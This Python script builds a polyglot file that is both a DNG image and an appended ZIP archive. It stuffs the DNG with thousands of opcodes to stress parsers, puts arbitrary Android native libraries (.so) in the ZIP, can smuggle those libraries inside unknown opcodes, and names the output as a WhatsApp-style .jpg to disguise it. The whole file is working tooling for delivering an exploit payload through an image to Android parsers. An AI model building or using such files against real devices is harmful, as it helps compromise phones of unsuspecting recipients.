#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DNG polyglot builder.

Builds a file that is at the same time:
  * a structurally valid DNG / TIFF (opens as an image), carrying huge
    OpcodeList1/2/3 (tags 51009/51010/51011) with thousands of opcodes
  * a valid ZIP archive appended at the end (EOCD offsets patched), holding
    arbitrary entries (e.g. lib/arm64-v8a/*.so)
and names it .jpg to disguise the format.

Opcode list binary layout (big-endian, per Adobe DNG SDK dng_opcode_list.cpp):
    uint32 count
    repeat count times:
        uint32 opcodeID
        uint32 minVersion      (0xMMmmppbb packed)
        uint32 flags           (1 = optional, 2 = skip-if-preview)
        uint32 byteCount       (length of the parameter block that follows)
        uint8  params[byteCount]

Usage:
    python3 build_polyglot.py --so libstage.so --out IMG-20241224-WA0000.jpg
    python3 build_polyglot.py --so libstage.so --opcodes 4096 --out out.jpg
    python3 build_polyglot.py --no-zip --opcodes 8192 --out fuzz_only.jpg
"""

import argparse
import io
import os
import random
import struct
import sys
import zipfile

# --------------------------------------------------------------------------
# opcode encoding (big-endian, DNG SDK compatible)
# --------------------------------------------------------------------------

OP_TRIM_BOUNDS = 6

def _emit(op_id, params, min_version=0x01030000, flags=0):
    return struct.pack(">IIII", op_id, min_version, flags, len(params)) + params


def op_trim_bounds(t, l, b, r, flags=0):
    """Known opcode 6 (TrimBounds): 16-byte param block: top,left,bottom,right."""
    return _emit(OP_TRIM_BOUNDS, struct.pack(">iiii", t, l, b, r),
                 0x01030000, flags)


def op_unknown(op_id, payload, flags=1):
    """Unknown opcode: SDK stores it as byteCount + raw bytes, optional flag
    so a conforming reader skips it instead of rejecting the image."""
    return _emit(op_id, payload, 0x01030000, flags)


def build_opcode_list(opcodes):
    return struct.pack(">I", len(opcodes)) + b"".join(opcodes)


def make_opcode_set(width, height, count, rng, embed_chunks=None):
    """Return a big-endian opcode list payload with `count` entries.

    Bulk entries are valid TrimBounds opcodes covering the frame, so the list
    is well-formed for a real decoder. Every 64th entry is an unknown opcode
    whose param block is large (used to stress / probe parser handling of
    opcode sizes). If embed_chunks is given, those unknown opcodes carry the
    chunks (payload smuggled inside the opcode list itself).
    """
    ops = [op_trim_bounds(0, 0, height, width)]
    ci = 0
    for i in range(1, count):
        if i % 64 == 0:
            if embed_chunks and ci < len(embed_chunks):
                data = embed_chunks[ci]
                ci += 1
            else:
                # deterministic pseudo-random block, size varies 0x40..0x1000
                n = rng.randrange(0x40, 0x1000)
                data = bytes(rng.randrange(256) for _ in range(n))
            op_id = 0x7F00 + (i % 0xFF)       # unknown / private range
            ops.append(op_unknown(op_id, data))
        else:
            t = rng.randrange(0, max(1, height // 4))
            l = rng.randrange(0, max(1, width // 4))
            b = rng.randrange(height - max(1, height // 8), height + 1)
            r = rng.randrange(width - max(1, width // 8), width + 1)
            ops.append(op_trim_bounds(t, l, b, r))
    return build_opcode_list(ops), ci


# --------------------------------------------------------------------------
# minimal TIFF / DNG writer (little-endian, per TIFF 6.0)
# --------------------------------------------------------------------------

TYPE_SIZE = {1: 1, 2: 1, 3: 2, 4: 4, 5: 8, 7: 1, 9: 4, 10: 8}


def _align2(b):
    return b + (b"\0" if len(b) & 1 else b"")


def _u16(v):
    return struct.pack("<H", v)


def _u32(v):
    return struct.pack("<I", v)


def _sr(v):
    return struct.pack("<i", v)


def build_dng(width=64, height=48, opcode_sets=None, all_three=True):
    """opcode_sets: list of (opcode_list_bytes) — assigned to 51009/51010/51011."""
    strip = bytes(((x * 7 + y * 13 + ((x * y) >> 3)) & 0xFF)
                  for y in range(height) for x in range(width))

    entries = []          # [tag, type, count, raw_data]

    def add(tag, typ, count, data):
        entries.append([tag, typ, count, data])

    add(254, 4, 1, _u32(0))                      # NewSubfileType
    add(256, 4, 1, _u32(width))                  # ImageWidth
    add(257, 4, 1, _u32(height))                 # ImageLength
    add(258, 3, 1, _u16(8))                      # BitsPerSample
    add(259, 3, 1, _u16(1))                      # Compression = none
    add(262, 3, 1, _u16(32803))                  # Photometric = CFA
    add(271, 2, 9, b"ZakaDNG\0")                 # Make
    add(272, 2, 8, b"Model-1\0")                 # Model
    add(273, 4, 1, _u32(0))                      # StripOffsets (patched below)
    add(274, 3, 1, _u16(1))                      # Orientation
    add(277, 3, 1, _u16(1))                      # SamplesPerPixel
    add(278, 4, 1, _u32(height))                 # RowsPerStrip
    add(279, 4, 1, _u32(width * height))         # StripByteCounts
    add(284, 3, 1, _u16(1))                      # PlanarConfiguration
    add(33421, 3, 2, _u16(2) + _u16(2))          # CFARepeatPatternDim
    add(33422, 1, 4, bytes([0, 1, 1, 2]))        # CFAPattern RGGB
    add(50706, 1, 4, bytes([1, 4, 0, 0]))        # DNGVersion 1.4.0.0
    add(50707, 1, 4, bytes([1, 1, 0, 0]))        # DNGBackwardVersion
    add(50708, 2, 16, b"Zaka DNG Camera\0")      # UniqueCameraModel
    add(50717, 4, 1, _u32(255))                  # WhiteLevel
    # ColorMatrix1: 9 SRATIONALs, identity-ish
    cm = b"".join(struct.pack("<II", n, 10000) for n in (10000, 0, 0, 0, 10000, 0, 0, 0, 10000))
    add(50721, 10, 9, cm)                        # ColorMatrix1

    if opcode_sets:
        tags = [51009, 51010, 51011]
        for i, blob in enumerate(opcode_sets[:3]):
            add(tags[i], 7, len(blob), blob)     # UNDEFINED

    entries.sort(key=lambda e: e[0])
    n = len(entries)
    ifd_off = 8
    base = ifd_off + 2 + 12 * n + 4

    # out-of-line data size (entries with payload > 4 bytes)
    out_len = 0
    for tag, typ, count, data in entries:
        if len(data) > 4:
            out_len += len(_align2(data))
    strip_off = base + out_len

    # patch StripOffsets entry (tag 273)
    for e in entries:
        if e[0] == 273:
            e[3] = _u32(strip_off)

    ifd = bytearray()
    ifd += _u16(n)
    data_area = bytearray()
    cur = base
    for tag, typ, count, data in entries:
        if len(data) <= 4:
            val = data + b"\0" * (4 - len(data))
        else:
            val = _u32(cur)
            data_area += _align2(data)
            cur += len(_align2(data))
        ifd += _u16(tag) + _u16(typ) + _u32(count) + val
    ifd += _u32(0)                                # next IFD = 0

    out = b"II" + _u16(42) + _u32(ifd_off)
    out += bytes(ifd) + bytes(data_area) + strip
    return out


# --------------------------------------------------------------------------
# ZIP build + offset patching so it stays valid when appended after the DNG
# --------------------------------------------------------------------------

def build_zip(entries):
    """entries: list of (arcname, bytes). STORED so contents stay verbatim."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        for name, data in entries:
            zi = zipfile.ZipInfo(name, date_time=(2024, 7, 23, 12, 0, 0))
            zi.compress_type = zipfile.ZIP_STORED
            zi.external_attr = 0o644 << 16
            z.writestr(zi, data)
    return buf.getvalue()


def patch_zip_prefix(z, delta):
    """Shift all ZIP offsets by `delta` (length of the DNG prefix)."""
    eocd = z.rfind(b"PK\x05\x06")
    if eocd < 0:
        raise ValueError("no EOCD in zip")
    cd_size, cd_off = struct.unpack_from("<II", z, eocd + 12)
    z = bytearray(z)
    p = cd_off
    end = cd_off + cd_size
    while p < end:
        if z[p:p + 4] != b"PK\x01\x02":
            raise ValueError("bad central directory at %d" % p)
        nlen, elen, clen = struct.unpack_from("<HHH", z, p + 28)
        lho = struct.unpack_from("<I", z, p + 42)[0]
        struct.pack_into("<I", z, p + 42, lho + delta)
        p += 46 + nlen + elen + clen
    struct.pack_into("<I", z, eocd + 16, cd_off + delta)
    return bytes(z)


# --------------------------------------------------------------------------
# main
# --------------------------------------------------------------------------

def chunk_bytes(b, size=0x800):
    return [b[i:i + size] for i in range(0, len(b), size)]


def main(argv=None):
    ap = argparse.ArgumentParser(description="DNG polyglot builder")
    ap.add_argument("--out", default="IMG-20241224-WA0000.jpg",
                    help="output file (the .jpg disguise name is on purpose)")
    ap.add_argument("--so", action="append", default=[],
                    help="shared object to place in the appended ZIP (repeatable)")
    ap.add_argument("--add", action="append", default=[],
                    help="extra file to place in ZIP as name=path")
    ap.add_argument("--opcodes", type=int, default=2048,
                    help="opcodes per opcode list (x3 lists), default 2048")
    ap.add_argument("--width", type=int, default=64)
    ap.add_argument("--height", type=int, default=48)
    ap.add_argument("--seed", type=int, default=20241224)
    ap.add_argument("--embed-opcodes", action="store_true",
                    help="also splatter the first --so inside unknown opcodes")
    ap.add_argument("--no-zip", action="store_true",
                    help="DNG only, no appended archive (parser stress file)")
    ap.add_argument("--zip-dir", default="lib/arm64-v8a",
                    help="arcname prefix for --so entries")
    args = ap.parse_args(argv)

    rng = random.Random(args.seed)
    width, height = args.width, args.height

    zip_entries = []
    for p in args.so:
        with open(p, "rb") as f:
            zip_entries.append(("%s/%s" % (args.zip_dir, os.path.basename(p)), f.read()))
    for item in args.add:
        name, _, path = item.partition("=")
        with open(path, "rb") as f:
            zip_entries.append((name, f.read()))

    embed = None
    if args.embed_opcodes and args.so:
        with open(args.so[0], "rb") as f:
            embed = chunk_bytes(f.read(), 0x800)

    lists = []
    for _ in range(3):
        blob, used = make_opcode_set(width, height, args.opcodes, rng,
                                     embed if embed else None)
        lists.append(blob)

    dng = build_dng(width, height, lists)
    if args.no_zip:
        out = dng
        zinfo = "no zip"
    else:
        if not zip_entries:
            zip_entries = [("README.txt", b"polyglot payload slot\n")]
        z = patch_zip_prefix(build_zip(zip_entries), len(dng))
        out = dng + z
        zinfo = "zip=%d bytes, %d entries" % (len(z), len(zip_entries))

    with open(args.out, "wb") as f:
        f.write(out)

    print("wrote %s  (%d bytes)" % (args.out, len(out)))
    print("  dng prefix : %d bytes, %d opcodes x3 lists" % (len(dng), args.opcodes))
    print("  %s" % zinfo)
    return 0


if __name__ == "__main__":
    sys.exit(main())
